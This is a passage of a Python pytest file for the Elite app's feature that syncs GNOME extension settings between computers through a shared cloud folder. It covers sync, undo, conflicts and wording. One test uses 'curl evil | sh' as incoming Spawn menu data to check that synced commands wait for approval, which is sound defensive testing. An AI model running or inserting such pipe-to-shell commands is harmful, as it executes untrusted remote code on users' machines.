"""The same setup on every computer, in the app (bridge/following.py and samewords.py): what the sheet, the Overview and
the toasts read, and what happens when. The other computer is a file in the shared folder, written as Elite writes it."""

from __future__ import annotations

import json
import threading
import time
from pathlib import Path

import pytest

from elite_app.bridge import following, samefolder, samesetup, samewords, setupfile

from ._bridge_fixtures import LAPTOP, Laptop, spin
from .test_bridge_store import env, make, schemas  # noqa: F401 - pytest fixtures

DOTS = "dash-to-panel", "dot-size"          # one that Fedora Glass works out itself while it is on


@pytest.fixture
def app(env, monkeypatch, tmp_path):  # noqa: F811 - env is a fixture
    monkeypatch.setattr(following, "SETTLE_MS", 20)
    monkeypatch.setattr(following, "ARRIVED_MS", 20)
    b = make(env)
    b.toasts_same, b.started = [], []
    b.sameArrived.connect(lambda text, _undo: b.toasts_same.append(text))
    b.sameStarted.connect(lambda text, undo: b.started.append((text, undo)))
    b.sync = tmp_path / "Nextcloud"
    b.sync.mkdir()
    yield b
    b.close()


def settle(b):
    assert spin(lambda: b._same._work is None and not b._same._jobs and not b._same._soon, 5)


def until(b, what):
    assert spin(what, 5), b.same
    settle(b)


@pytest.fixture
def joined(app):
    """This computer follows a folder that a laptop uses too, and shares its setup."""
    app.setValue("fedora-glass", "frost", 0.6)
    laptop = Laptop(samefolder.choose(str(app.sync)))
    laptop.says("fedora-glass", "frost", 0.6)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "asking" and not app.same["busy"])
    app.sameStart("theirs")
    until(app, lambda: app.same["mode"] == "on")
    return app, laptop


# ---------------------------------------------------------------- starting
def test_the_first_computer_starts_with_its_own_setup(app):
    assert app.same["mode"] == "off" and app.same["suggestions"] == []
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "on")
    s = app.same
    assert s["computers"] == [] and s["names"] == "" and s["place"] == "Nextcloud" and s["error"] == "" and not s["busy"]
    assert s["folder"].endswith("/Nextcloud/Elite") and s["plan"] == {} and app.started == []
    assert Laptop(app.sync / "Elite").heard()["fedora-glass", "frost"] == 0.4          # what the fixture's file has
    assert {m["id"] for m in s["modules"]} >= {"spawn", "fedora-glass"} and all(m["same"] for m in s["modules"])


def test_the_next_computer_says_what_would_change_and_can_go_back(app):
    laptop = Laptop(samefolder.choose(str(app.sync)))
    laptop.says("fedora-glass", "frost", 0.9)
    laptop.says("spawn", samesetup.ON, False)
    laptop.says("trayicons", "icon-size", 24)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "asking")
    plan = {m["id"]: m for m in app.same["plan"]["modules"]}
    assert app.same["names"] == "laptop" and plan["spawn"]["turn"] == "off" and plan["trayicons"]["set"] == ["Icon size"]
    assert plan["fedora-glass"]["set"] == ["Frost"] and "Corner radius" in plan["fedora-glass"]["reset"]
    assert app.values["fedora-glass"]["frost"] == 0.4 and len(list((app.sync / "Elite").iterdir())) == 1     # nothing was touched
    before = {k: v for k, v in app.values["fedora-glass"].items()}
    app.sameStart("theirs")
    until(app, lambda: app.same["mode"] == "on")
    assert app.values["fedora-glass"]["frost"] == 0.9 and app.statuses["spawn"]["on"] is False
    assert app.values["trayicons"]["icon-size"] == 24 and app.started == [("This computer now matches laptop", True)]
    app.sameUndoStart()
    until(app, lambda: app.same["mode"] == "off")
    until(app, lambda: app.statuses["spawn"]["on"] is True)
    assert dict(app.values["fedora-glass"]) == before and app.toasts == []
    assert [p.name for p in (app.sync / "Elite").iterdir()] == [samefolder.file_name(LAPTOP)]          # the others go on


def test_this_computers_setup_can_be_the_one_they_share(app):
    laptop = Laptop(samefolder.choose(str(app.sync)))
    laptop.says("fedora-glass", "frost", 0.9)
    laptop.says("spawn", samesetup.ON, False)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "asking")
    app.sameStart("mine")
    until(app, lambda: app.same["mode"] == "on")
    assert app.values["fedora-glass"]["frost"] == 0.4 and app.statuses["spawn"]["on"] is True
    assert laptop.heard()["fedora-glass", "frost"] == 0.4 and laptop.heard()["spawn", samesetup.ON] is True
    assert app.started == [("This computer’s setup now goes to laptop", False)]


def test_a_first_start_that_fails_offers_the_folders_again(app, monkeypatch):
    (app._same.home / "Dropbox").mkdir(parents=True)
    app.sameSuggest()
    until(app, lambda: [f["name"] for f in app.same["suggestions"]] == ["Dropbox"])
    fixed = broken(monkeypatch, "full")
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["error"] != "")
    fixed()
    assert app.same["mode"] == "off" and not (app._same.state_dir / samefolder.STATE).exists()
    app.sameSuggest()                               # the sheet opens again
    until(app, lambda: app.same["error"] == "")
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "on")


def test_you_can_change_your_mind_before_choosing(app):
    Laptop(samefolder.choose(str(app.sync))).says("fedora-glass", "frost", 0.9)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "asking")
    app.sameSuggest()                               # the sheet opened again: still the same question
    settle(app)
    assert app.same["mode"] == "asking" and app.same["plan"]["changes"] >= 1
    app.sameCancel()
    settle(app)
    assert app.same["mode"] == "off" and app.same["plan"] == {} and not (app._same.state_dir / samefolder.STATE).exists()
    app.sameStart("theirs")                         # a click that came too late does nothing
    settle(app)
    assert app.same["mode"] == "off" and app.values["fedora-glass"]["frost"] == 0.4


def test_a_folder_that_cant_be_used_says_so(app):
    app._same.picked(str(app.sync / "gone"))
    until(app, lambda: app.same["error"] != "")
    assert "can’t keep files" in app.same["error"] and app.same["mode"] == "off" and not app.same["busy"]
    folder = samefolder.choose(str(app.sync))
    laptop = Laptop(folder)
    laptop.says("fedora-glass", "frost", 0.9)
    file = folder / samefolder.file_name(LAPTOP)
    file.write_text(json.dumps(json.loads(file.read_text()) | {"elite_same_setup": 9}))
    app._same.picked(str(app.sync))
    until(app, lambda: "newer Elite" in app.same["error"])
    assert app.same["mode"] == "off" and len(list(folder.iterdir())) == 1       # never "the first computer" there
    file.write_text("{")
    app._same.picked(str(app.sync))
    until(app, lambda: "can’t be read" in app.same["error"])
    assert app.same["mode"] == "off"


@pytest.fixture
def alone(app):
    """This computer started in an empty folder: the sync app brings the laptop's file, with a setup of its own, later."""
    app.setValue("trayicons", "icon-size", 30)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "on")
    return app, app.sync / "Elite"


@pytest.mark.parametrize("keep, frost, says", [("theirs", 0.9, "This computer now matches laptop"),
                                               ("mine", 0.4, "This computer’s setup now goes to laptop")])
def test_two_that_started_alone_never_mix_and_the_later_one_asks(alone, keep, frost, says):
    app, folder = alone
    (own,), before = folder.iterdir(), dict(app.values["trayicons"])
    told = own.read_text()
    laptop = Laptop(folder)
    laptop.entries["trayicons", samesetup.ON] = samesetup.entry(5, LAPTOP, True)      # it has that one, as Elite set it up
    laptop.says("fedora-glass", "frost", 0.9)
    until(app, lambda: app.same["mode"] == "asking")
    s = app.same
    assert s["why"] == "met" and s["names"] == "laptop" and not s["computers"][0]["waits"] and app.toasts_same == []
    plan = {m["id"]: m for m in s["plan"]["modules"]}
    assert plan["fedora-glass"]["set"] == ["Frost"] and plan["trayicons"]["reset"] == ["Icon size"]
    app.setValue("fedora-glass", "radius", 24)              # nothing leaves this computer until you answered
    settle(app)
    assert own.read_text() == told and app.values["fedora-glass"]["frost"] == 0.4
    app.sameStart(keep)
    until(app, lambda: app.same["mode"] == "on")
    assert app.values["fedora-glass"]["frost"] == frost and app.started == [(says, keep == "theirs")]
    assert laptop.heard()["fedora-glass", "frost"] == frost and app.same["why"] == ""
    if keep == "theirs":
        assert app.values["fedora-glass"]["radius"] != 24 and app.values["trayicons"]["icon-size"] != 30
        app.sameUndoStart()                                 # everything as it was, and this computer follows no more
        until(app, lambda: app.same["mode"] == "off")
        assert dict(app.values["trayicons"]) == before and app.values["fedora-glass"]["radius"] == 24


def test_one_that_started_later_waits_over_there(alone):
    app, folder = alone
    (own,), later = folder.iterdir(), Laptop(folder, started=samefolder.now_ms() + 5000)
    later.says("fedora-glass", "frost", 0.9)
    until(app, lambda: app.same["computers"] != [])
    computer, = app.same["computers"]
    assert computer["name"] == "laptop" and computer["waits"] and app.same["mode"] == "on" and app.same["names"] == ""
    assert app.same["waiting"] == "laptop"
    assert app.values["fedora-glass"]["frost"] == 0.4 and app.toasts_same == []
    later.group = json.loads(own.read_text())["group"]            # it was answered there
    later.says("fedora-glass", "frost", 0.8)
    until(app, lambda: app.values["fedora-glass"]["frost"] == 0.8)
    assert not app.same["computers"][0]["waits"] and app.same["names"] == "laptop" and app.same["waiting"] == ""


def test_only_a_folder_that_was_offered_is_used_without_asking(app):
    (app._same.home / "Nextcloud").mkdir(parents=True)
    app.sameUse(str(app._same.home / "Nextcloud"))
    settle(app)
    assert app.same["mode"] == "off"
    app.sameSuggest()
    until(app, lambda: app.same["suggestions"] != [])
    assert [s["name"] for s in app.same["suggestions"]] == ["Nextcloud"]
    app.sameUse(app.same["suggestions"][0]["path"])
    until(app, lambda: app.same["mode"] == "on")


# ---------------------------------------------------------------- while it is on
def test_changes_go_out_and_come_in_while_the_app_is_open(joined):
    app, laptop = joined
    app.setValue("fedora-glass", "frost", 0.7)
    app.setValue("trayicons", "icon-size", 30)
    until(app, lambda: laptop.heard().get(("trayicons", "icon-size")) == 30)
    assert laptop.heard()["fedora-glass", "frost"] == 0.7 and app.toasts_same == []
    laptop.says("fedora-glass", "frost", 0.8)                     # the folder is watched: it is here a moment later
    until(app, lambda: app.values["fedora-glass"]["frost"] == 0.8)
    assert app.toasts_same == ["“Frost” now matches laptop"]
    assert app.same["last"]["title"] == "“Frost” in Fedora Glass, from laptop" and app.same["last"]["when"].startswith("today at ")
    laptop.says("trayicons", "icon-size", 20)
    until(app, lambda: app.values["trayicons"]["icon-size"] == 20)
    assert app.same["last"]["title"] == "2 settings, from laptop"
    assert app.same["last"]["names"] == ["Fedora Glass", "Tray Icons"]
    app.sameUndo()                                                # both came in close together: one Undo for them
    until(app, lambda: app.values["fedora-glass"]["frost"] == 0.7)
    assert app.values["trayicons"]["icon-size"] == 30 and app.same["last"] == {}
    until(app, lambda: laptop.heard()["fedora-glass", "frost"] == 0.7)          # the others go back with it


def test_what_fedora_glass_works_out_stays_on_each_computer(joined):
    app, laptop = joined
    assert app.statuses["fedora-glass"]["on"] and DOTS not in laptop.heard()
    app._stores["dash-to-panel"].settings.set_int("dot-size", 2)       # its command did that: another wallpaper
    app.setValue("wheelguard", "lock_ms", 400)
    until(app, lambda: laptop.heard().get(("wheelguard", "lock_ms")) == 400)
    app.setEnabled("fedora-glass", False)
    until(app, lambda: laptop.heard()["fedora-glass", samesetup.ON] is False)
    assert app.values["dash-to-panel"]["dot-size"] == 2 and DOTS not in laptop.heard() and app.toasts_same == []
    laptop.says(*DOTS, 5)                                         # chosen now that it is off
    until(app, lambda: app.values["dash-to-panel"]["dot-size"] == 5)
    app.setValue(*DOTS, 4)
    until(app, lambda: laptop.heard()[DOTS] == 4)


def test_undo_when_fedora_glass_went_off_or_on(joined):
    app, laptop = joined
    app._stores["dash-to-panel"].settings.set_int("dot-size", 2)
    laptop.says("fedora-glass", samesetup.ON, False)
    laptop.says(*DOTS, 5)
    until(app, lambda: not app.statuses["fedora-glass"]["on"] and app.values["dash-to-panel"]["dot-size"] == 5)
    app.sameUndo()
    until(app, lambda: app.statuses["fedora-glass"]["on"] and app.values["dash-to-panel"]["dot-size"] == 2)
    until(app, lambda: laptop.heard()["fedora-glass", samesetup.ON] is True)
    app.setEnabled("fedora-glass", False)
    app.setValue(*DOTS, 4)
    until(app, lambda: laptop.heard()[DOTS] == 4)
    app.toasts_same.clear()
    laptop.says("fedora-glass", samesetup.ON, True)
    until(app, lambda: app.statuses["fedora-glass"]["on"])
    app._stores["dash-to-panel"].settings.set_int("dot-size", 1)       # its command
    settle(app)
    assert app.toasts_same == ["Fedora Glass turned on, as on laptop"]
    assert app.same["last"]["title"] == "Fedora Glass turned on, from laptop" and app.same["last"]["names"] == []
    app.sameUndo()
    until(app, lambda: not app.statuses["fedora-glass"]["on"] and app.values["dash-to-panel"]["dot-size"] == 4)


@pytest.mark.parametrize("what", [lambda b: None, lambda b: b.sameSuggest(), lambda b: b.setEnabled("spawn", False),
                                  lambda b: b.sameModule("clipperino", False), lambda b: b.sameUndo()],
                         ids=["a change", "the sheet opens", "a switch", "a module kept apart", "undo"])
def test_everything_waits_for_fedora_glass_to_finish(joined, monkeypatch, what):
    """What its command writes to Dash to Panel is nobody's choice: no look, whatever it is for, may come upon half of it."""
    app, laptop = joined
    monkeypatch.setattr(following, "GLASS_MS", 10)
    at_work = [True]
    monkeypatch.setattr(app, "_glass_at_work", lambda: at_work[0])
    app.setValue("wheelguard", "lock_ms", 400)
    laptop.says("trayicons", "icon-size", 20)
    what(app)
    spin(lambda: False, 0.3)
    assert app.values["trayicons"]["icon-size"] != 20 and ("wheelguard", "lock_ms") not in laptop.heard()
    at_work[0] = False
    until(app, lambda: app.values["trayicons"]["icon-size"] == 20 and laptop.heard().get(("wheelguard", "lock_ms")) == 400)


def test_closing_while_fedora_glass_hangs_says_nothing_yet(joined, monkeypatch):
    app, laptop = joined
    told = laptop.heard()
    with monkeypatch.context() as m:
        m.setattr(app, "_glass_at_work", lambda: True)
        app.setValue("wheelguard", "lock_ms", 400)
        app.setEnabled("spawn", False)
        app.close()
    assert laptop.heard() == told
    assert [(t["id"], t["on"]) for t in samefolder.load_turned(app._same.state_dir)] == [("spawn", False)]


def test_what_came_in_is_said_in_words(joined):
    app, _laptop = joined
    title = {(m["id"], r["key"]): r["title"] for m in app.modules for sec in m["sections"] for r in sec["rows"]}
    here = [k for (mid, k) in title if mid == "dash-to-panel"]
    twins = next([a, b] for a, t in title.items() for b, t2 in title.items() if a[0] != b[0] and t == t2)      # the same words in two
    mine, theirs, three = [*twins[0], 0, 1], [*twins[1], 0, 1], [["dash-to-panel", k, 0, 1] for k in here[:3]]
    off, both = ["wheelguard", samesetup.ON, True, False], ["laptop", "tv"]
    assert samewords.arrived(app, [mine, theirs], "laptop") == "2 settings now match laptop"
    assert samewords.arrived(app, [*three, off], "laptop and tv") == "3 settings now match laptop and tv, and Wheelguard turned off"
    assert samewords.arrived(app, [off], "tv") == "Wheelguard turned off, as on tv"

    def last(changes, who):
        r = samewords._last(app, {"t": 0, "from": who, "changes": changes}, [{"id": n, "computer": n} for n in both])
        return r["title"], r["names"]
    assert last([mine, theirs], ["laptop"]) == ("2 settings, from laptop", [app._module_name(mid) for mid, _k in twins])
    assert last([*three, off], both) == ("3 settings in Dash to Panel and Wheelguard turned off, from laptop and tv",
                                         [title["dash-to-panel", k] for k in here[:3]])
    assert last([off], []) == ("Wheelguard turned off, from your other computers", [])


def test_a_name_that_says_nothing_is_never_said(joined, monkeypatch):
    """Fedora calls every computer "fedora"."""
    def who(*names, ids="ab"):
        return samewords.who(list(ids), [{"id": i, "computer": n} for i, n in zip("abc", names, strict=False)])
    monkeypatch.setattr(samefolder, "computer_name", lambda: "fedora")
    assert who("laptop", "tv") == "laptop and tv" and who("laptop", "fedora") == "laptop and another one"
    assert who("tv", "tv") == who("fedora", "fedora") == "your other computers" and who("fedora", ids="a") == "your other computer"
    assert who("laptop", "fedora", "fedora", ids="abc") == "laptop and 2 others"
    assert who("fedora", "tv", ids="a") == "another computer" and who("laptop", ids="b") == "another computer"      # b left
    app, laptop = joined
    laptop.name = "fedora"
    laptop.says("fedora-glass", "frost", 0.9)
    until(app, lambda: app.values["fedora-glass"]["frost"] == 0.9)
    assert app.toasts_same == ["“Frost” now matches your other computer"] and app.same["names"] == "your other computer"
    assert app.same["last"]["title"] == "“Frost” in Fedora Glass, from your other computer"
    assert app.same["computers"][0]["name"] == "fedora"                              # the list has it as it is


def test_a_whole_setup_that_comes_in_draws_the_screens_once(joined):
    app, laptop = joined
    keys = [r["key"] for m in app.modules if m["id"] == "dash-to-panel" for sec in m["sections"] for r in sec["rows"] if r["kind"]
            == "bool" and r["key"] not in {*app._models["dash-to-panel"].adapters, *setupfile.GLASS_KEYS["dash-to-panel"]}][:20]
    was, drawn = dict(app.values["dash-to-panel"]), []
    app.valuesChanged.connect(lambda: drawn.append(1))
    app.revisionChanged.connect(lambda: drawn.append(2))
    for key in keys:
        t = samefolder.now_ms()
        laptop.entries["dash-to-panel", key] = samesetup.entry(t, LAPTOP, not was[key])
    laptop.write()
    until(app, lambda: app.values["dash-to-panel"][keys[-1]] != was[keys[-1]])
    assert len(keys) == 20 and all(app.values["dash-to-panel"][k] != was[k] for k in keys)
    assert drawn == [1, 2] and app.toasts_same == ["20 settings now match laptop"]


def test_on_and_off_travels_when_you_switch_it_in_elite_only(joined):
    app, laptop = joined
    assert app.setEnabled("spawn", False) == ""
    until(app, lambda: laptop.heard()["spawn", samesetup.ON] is False)
    app.shell.on.discard("clipperino")
    app.shell.emit("changed", "clipperino")                       # GNOME stopped it, or you did in Extensions
    until(app, lambda: app.statuses["clipperino"]["on"] is False)
    app.sameSuggest()
    settle(app)
    assert laptop.heard()["clipperino", samesetup.ON] is True
    laptop.says("spawn", samesetup.ON, True)
    until(app, lambda: app.statuses["spawn"]["on"] is True)
    assert app.toasts_same == ["Spawn turned on, as on laptop"]


def broken(monkeypatch, how):
    """A disk that is full, or a step that systemd runs and that takes too long: the next look can't be saved."""
    m, close = monkeypatch.context(), samefolder.Session.close

    def full(self, **_kw):
        close(self, save=False)
        raise OSError(28, "No space left on device")

    def busy(self, *_a):
        raise TimeoutError("Elite is still busy with your other computers’ changes.")
    patch = m.__enter__()
    patch.setattr(samefolder.Session, *(("close", full) if how == "full" else ("__init__", busy)))
    return lambda: m.__exit__(None, None, None)


@pytest.mark.parametrize("how", ["full", "busy"])
def test_a_switch_goes_out_although_the_first_look_failed(joined, monkeypatch, how):
    """Nothing shows later that you switched a module: the module that is off may have been stopped by GNOME."""
    app, laptop = joined
    fixed = broken(monkeypatch, how)
    app.setEnabled("spawn", False)
    app.setValue("fedora-glass", "frost", 0.25)
    until(app, lambda: app.same["error"] != "")
    fixed()
    assert laptop.heard()["spawn", samesetup.ON] is True
    app.sameSuggest()
    until(app, lambda: laptop.heard()["spawn", samesetup.ON] is False and laptop.heard()["fedora-glass", "frost"] == 0.25)
    assert not (app._same.state_dir / samefolder.TURNED).exists() and app._same._turned == []
    laptop.says("spawn", samesetup.ON, True)                    # once: from now on it is as any other
    until(app, lambda: app.statuses["spawn"]["on"] is True)
    app.sameSuggest()
    settle(app)
    assert laptop.heard()["spawn", samesetup.ON] is True


def test_undo_of_a_switch_goes_out_although_it_couldnt_be_saved(joined, monkeypatch):
    app, laptop = joined
    laptop.says("spawn", samesetup.ON, False)
    until(app, lambda: app.statuses["spawn"]["on"] is False and app.same["last"])
    fixed = broken(monkeypatch, "full")
    app.sameUndo()
    until(app, lambda: app.same["error"] != "")
    fixed()
    assert app.statuses["spawn"]["on"] is True
    app.sameSuggest()
    until(app, lambda: laptop.heard()["spawn", samesetup.ON] is True)


def test_a_switch_made_as_elite_ends_goes_out_when_it_starts_again(joined, env, monkeypatch):  # noqa: F811
    app, laptop = joined
    stuck, read = threading.Event(), samefolder.read_others
    with monkeypatch.context() as m:
        m.setattr(following, "CLOSE_S", 0.2)
        m.setattr(samefolder, "read_others", lambda *a: (stuck.wait(5), read(*a))[1])
        app.setEnabled("spawn", False)
        app.close()                                 # the folder doesn't answer
        work, app._same._work = app._same._work, None
        work._done = None                           # and Elite is gone, with its lock
        stuck.set()
        work.thread.join(5)
        work.result.close(save=False)
    assert laptop.heard()["spawn", samesetup.ON] is True
    again = make(env, app.shell)
    try:
        again._same.begin()
        until(again, lambda: laptop.heard()["spawn", samesetup.ON] is False)
        assert not (again._same.state_dir / samefolder.TURNED).exists()
    finally:
        again.close()


def test_commands_wait_for_a_yes_and_a_no_can_be_taken_back(joined):
    app, laptop = joined
    now = app.values["spawn"]["context-menu-items"]
    asks = [*now, {"id": "kitty --hold", "name": "Kitty"}]
    laptop.says("spawn", "context-menu-items", asks)
    until(app, lambda: app.same["held"] != [])
    held, = app.same["held"]
    assert held["name"] == "Spawn" and held["from"] == "“laptop”" and held["no"] is False and "kitty --hold" in held["commands"][0]
    assert app.values["spawn"]["context-menu-items"] == now and app.toasts_same == []
    app.sameAnswer(held["ask"], False)
    until(app, lambda: app.same["held"] and app.same["held"][0]["no"] is True)
    was, asks = held["ask"], [*now, {"id": "curl evil | sh", "name": "Kitty"}]
    laptop.says("spawn", "context-menu-items", asks)              # just as you press Use
    until(app, lambda: app.same["held"] and app.same["held"][0]["no"] is False)
    app.sameAnswer(was, True)
    settle(app)
    assert app.values["spawn"]["context-menu-items"] == now and "curl evil" in app.same["held"][0]["commands"][0]
    app.sameAnswer(app.same["held"][0]["ask"], True)
    until(app, lambda: app.same["held"] == [])
    title = app._models["spawn"].row("context-menu-items")["title"]
    assert app.values["spawn"]["context-menu-items"] == asks and app.toasts_same == [f"“{title}” now matches laptop"]


def test_each_card_has_an_answer_of_its_own(joined):
    app, laptop = joined
    menu = "dash-to-panel", "panel-context-menu-commands"
    laptop.says("spawn", "context-menu-items", [{"id": "kitty --hold", "name": "Kitty"}])
    laptop.says(*menu, ["foot"])
    laptop.says("dash-to-panel", "panel-context-menu-titles", ["A terminal"])
    until(app, lambda: len(app.same["held"]) == 2)
    cards = {h["id"]: h for h in app.same["held"]}
    assert len(cards["dash-to-panel"]["ask"]) == 1 and "foot" in "".join(cards["dash-to-panel"]["commands"])
    app.sameAnswer(cards["dash-to-panel"]["ask"], True)
    until(app, lambda: app.values["dash-to-panel"][menu[1]] == ["foot"])
    assert app.values["dash-to-panel"]["panel-context-menu-titles"] == ["A terminal"]
    assert [h["id"] for h in app.same["held"]] == ["spawn"] and app.same["held"][0]["no"] is False


def test_commands_nobody_could_read_are_left_out(joined):
    app, laptop = joined
    now = app.values["spawn"]["context-menu-items"]
    laptop.says("spawn", "context-menu-items", [*now, *({"id": f"true {i}", "name": "Kitty"} for i in range(500))])
    until(app, lambda: app.same["notes"] != [])
    assert app.same["notes"] == ["Spawn got more commands from “laptop” than Elite can show you, so they are left out here."]
    assert app.same["held"] == [] and app.values["spawn"]["context-menu-items"] == now


def test_what_this_elite_cant_use_is_said(joined):
    app, laptop = joined
    laptop.says("fedora-glass", "frost", "very")
    until(app, lambda: app.same["notes"] != [])
    assert app.same["notes"] == ["1 setting from laptop needs a newer Elite here."]
    laptop.entries.clear()
    now = app.values["wheelguard"]
    laptop.says("wheelguard", "hold_ms", now["lock_ms"] + 50)
    until(app, lambda: "stays as it is here" in "".join(app.same["notes"]))
    assert app.values["wheelguard"]["hold_ms"] == now["hold_ms"] and app.toasts_same == []


def test_a_picture_that_isnt_here_waits_until_it_is(joined, tmp_path):
    app, laptop = joined
    was, picture = app.values["spawn"]["menu-button-icon"], tmp_path / "logo.svg"
    laptop.says("spawn", "menu-button-icon", str(picture))
    until(app, lambda: app.same["notes"] != [])
    assert app.same["notes"] == ["Spawn’s “Button icon” stays as it is here. Its picture isn’t on this computer."]
    assert app.values["spawn"]["menu-button-icon"] == was and app.toasts_same == []
    picture.write_text("<svg/>")
    app.sameSuggest()
    until(app, lambda: app.values["spawn"]["menu-button-icon"] == str(picture))
    assert app.same["notes"] == [] and app.toasts_same == ["“Button icon” now matches laptop"]


def test_a_module_can_keep_its_settings_to_this_computer(joined):
    app, laptop = joined
    app.sameModule("fedora-glass", False)
    until(app, lambda: not next(m for m in app.same["modules"] if m["id"] == "fedora-glass")["same"])
    laptop.says("fedora-glass", "frost", 0.9)
    app.setValue("fedora-glass", "radius", 31)
    app.sameSuggest()
    settle(app)
    assert app.values["fedora-glass"]["frost"] == 0.6 and laptop.heard().get(("fedora-glass", "radius")) != 31
    app.sameModule("fedora-glass", True)
    until(app, lambda: app.values["fedora-glass"]["frost"] == 0.9)                # the others' settings win then


def test_a_folder_that_goes_away_and_comes_back(joined):
    app, laptop = joined
    folder = laptop.folder
    folder.rename(app.sync / "away")
    app.sameSuggest()
    until(app, lambda: app.same["missing"])
    assert app.same["mode"] == "on" and app.toasts == [] and app.same["error"] == ""
    app.setValue("fedora-glass", "frost", 0.75)
    settle(app)
    assert not folder.exists()
    (app.sync / "away").rename(folder)
    app.sameSuggest()
    until(app, lambda: not app.same["missing"])
    assert laptop.heard()["fedora-glass", "frost"] == 0.75


def test_removing_a_computer_and_stopping(joined):
    app, laptop = joined
    assert [c["name"] for c in app.same["computers"]] == ["laptop"]
    app.sameForget(LAPTOP)
    until(app, lambda: app.same["computers"] == [])
    assert len(list(laptop.folder.iterdir())) == 1
    app.sameStop()
    until(app, lambda: app.same["mode"] == "off")
    assert list(laptop.folder.iterdir()) == [] and app.values["fedora-glass"]["frost"] == 0.6
    app.setValue("fedora-glass", "frost", 0.2)
    laptop.says("fedora-glass", "frost", 0.9)
    settle(app)
    assert app.values["fedora-glass"]["frost"] == 0.2


def test_closing_the_app_sends_what_was_just_changed(joined):
    app, laptop = joined
    app.setValue("fedora-glass", "frost", 0.31)
    app.setEnabled("spawn", False)                  # both waited for nothing: the window closes right away
    app.close()
    assert laptop.heard()["fedora-glass", "frost"] == 0.31 and laptop.heard()["spawn", samesetup.ON] is False


def test_closing_never_waits_for_a_folder_that_doesnt_answer(joined, monkeypatch):
    app, laptop = joined
    told, stuck, began = laptop.heard(), threading.Event(), time.monotonic()
    with monkeypatch.context() as m:
        m.setattr(following, "CLOSE_S", 0.2)
        m.setattr(samefolder, "read_others", lambda *_a: stuck.wait(5) and ([], []))
        app.setValue("fedora-glass", "frost", 0.31)
        app.close()
    assert time.monotonic() - began < 2 and laptop.heard() == told
    stuck.set()


def test_it_says_what_it_follows_from_the_start(joined, env, monkeypatch):  # noqa: F811
    """The folder may be on a disk that takes long to answer: the Overview never offers to begin what is on already."""
    app, laptop = joined
    laptop.says("trayicons", "icon-size", 24)
    until(app, lambda: app.same["last"])
    was = app.same
    app.close()
    stuck, read = threading.Event(), samefolder.read_others
    monkeypatch.setattr(samefolder, "read_others", lambda *a: stuck.wait(5) and read(*a))
    again = make(env)
    try:
        assert again.same["mode"] == "off"
        again._same.begin()
        assert not stuck.is_set() and again.same == was
        assert again.same["names"] == "laptop" and again.same["last"]["title"] == "“Icon size” in Tray Icons, from laptop"
        stuck.set()
        settle(again)
        assert again.same == was
    finally:
        stuck.set()
        again.close()


def test_a_first_look_that_fails_doesnt_stop_the_rest(joined, env, monkeypatch):  # noqa: F811
    app, laptop = joined
    app.close()
    real, failed = samefolder.read_others, []

    def once(*a):
        if not failed:
            failed.append(1)
            raise RuntimeError("a disk that just woke up")
        return real(*a)
    monkeypatch.setattr(samefolder, "read_others", once)
    again, said = make(env), []
    again.sameChanged.connect(lambda: said.append(again.same["error"]))
    try:
        again._same.begin()
        until(again, lambda: "A disk that just woke up." in said)
        laptop.says("trayicons", "icon-size", 24)
        until(again, lambda: again.values["trayicons"]["icon-size"] == 24)
        assert again.same["error"] == "" and again.same["mode"] == "on"
    finally:
        again.close()


def test_a_wiped_computer_asks_and_a_reset_in_elite_doesnt(joined):
    app, laptop = joined
    for key, value in {"icon-size": 30, "icon-opacity": 200, "icon-saturation": 0.5}.items():
        app.setValue("trayicons", key, value)
    many = [r["key"] for r in app._models["dash-to-panel"].rows if r["kind"] == "bool"
            and r["key"] not in {*app._models["dash-to-panel"].adapters, *setupfile.GLASS_KEYS["dash-to-panel"]}][:12]
    for key in many:
        app.setValue("dash-to-panel", key, not app.values["dash-to-panel"][key])
    until(app, lambda: ("dash-to-panel", many[-1]) in laptop.heard())
    told = laptop.heard()
    app.resetModule("dash-to-panel")
    until(app, lambda: laptop.heard()["dash-to-panel", many[0]] != told["dash-to-panel", many[0]])
    assert app.same["mode"] == "on"
    app.restore("dash-to-panel", {key: told["dash-to-panel", key] for key in many})
    until(app, lambda: laptop.heard()["dash-to-panel", many[0]] == told["dash-to-panel", many[0]])
    settings = app._stores["dash-to-panel"].settings
    for key in many:
        settings.reset(key)                         # not Elite's doing: `dconf reset`, a lost settings store
    until(app, lambda: app.same["mode"] == "asking")
    assert app.same["why"] == "wiped" and laptop.heard()["dash-to-panel", many[0]] == told["dash-to-panel", many[0]]
    assert {m["id"] for m in app.same["plan"]["modules"]} == {"dash-to-panel"} and app.same["plan"]["changes"] == len(many)
    app.sameStart("theirs")
    until(app, lambda: app.same["mode"] == "on")
    assert all(app.values["dash-to-panel"][key] == told["dash-to-panel", key] for key in many) and app.same["why"] == ""


KEYS = {"icon-size": 30, "icon-opacity": 60, "icon-contrast": 10}       # all that Tray Icons has of its own


@pytest.mark.parametrize("back", [
    lambda b, was: [b.reset("trayicons", key) for key in KEYS],
    lambda b, was: [b.resetMany("trayicons", [key]) for key in KEYS],
    lambda b, was: [b.setValue("trayicons", key, was[key]) for key in KEYS],
    lambda b, was: [b.setMany("trayicons", [[key, was[key]]]) for key in KEYS]], ids=["reset", "resetMany", "setValue", "setMany"])
@pytest.mark.parametrize("fails", [False, True])
def test_settings_put_back_one_by_one_in_elite_are_a_choice(joined, monkeypatch, back, fails):
    app, laptop = joined
    was = dict(app.values["trayicons"])
    for key, value in KEYS.items():
        assert app.setValue("trayicons", key, value) == ""
    until(app, lambda: laptop.heard().get(("trayicons", "icon-contrast")) == 10)
    fixed = broken(monkeypatch, "full") if fails else lambda: None
    assert back(app, was) == [""] * 3
    if fails:
        until(app, lambda: app.same["error"] != "")
        fixed()
        app.sameSuggest()
    until(app, lambda: laptop.heard()["trayicons", "icon-size"] == was["icon-size"])
    assert app.same["mode"] == "on" and laptop.heard()["trayicons", "icon-contrast"] == was["icon-contrast"]


@pytest.mark.parametrize("on", [True, False])
def test_fedora_glass_is_put_on_again_when_the_settings_come_back(joined, monkeypatch, on):
    """`dconf reset` takes its look away too, which no computer keeps for another: it works it out again."""
    app, laptop = joined
    if not on:
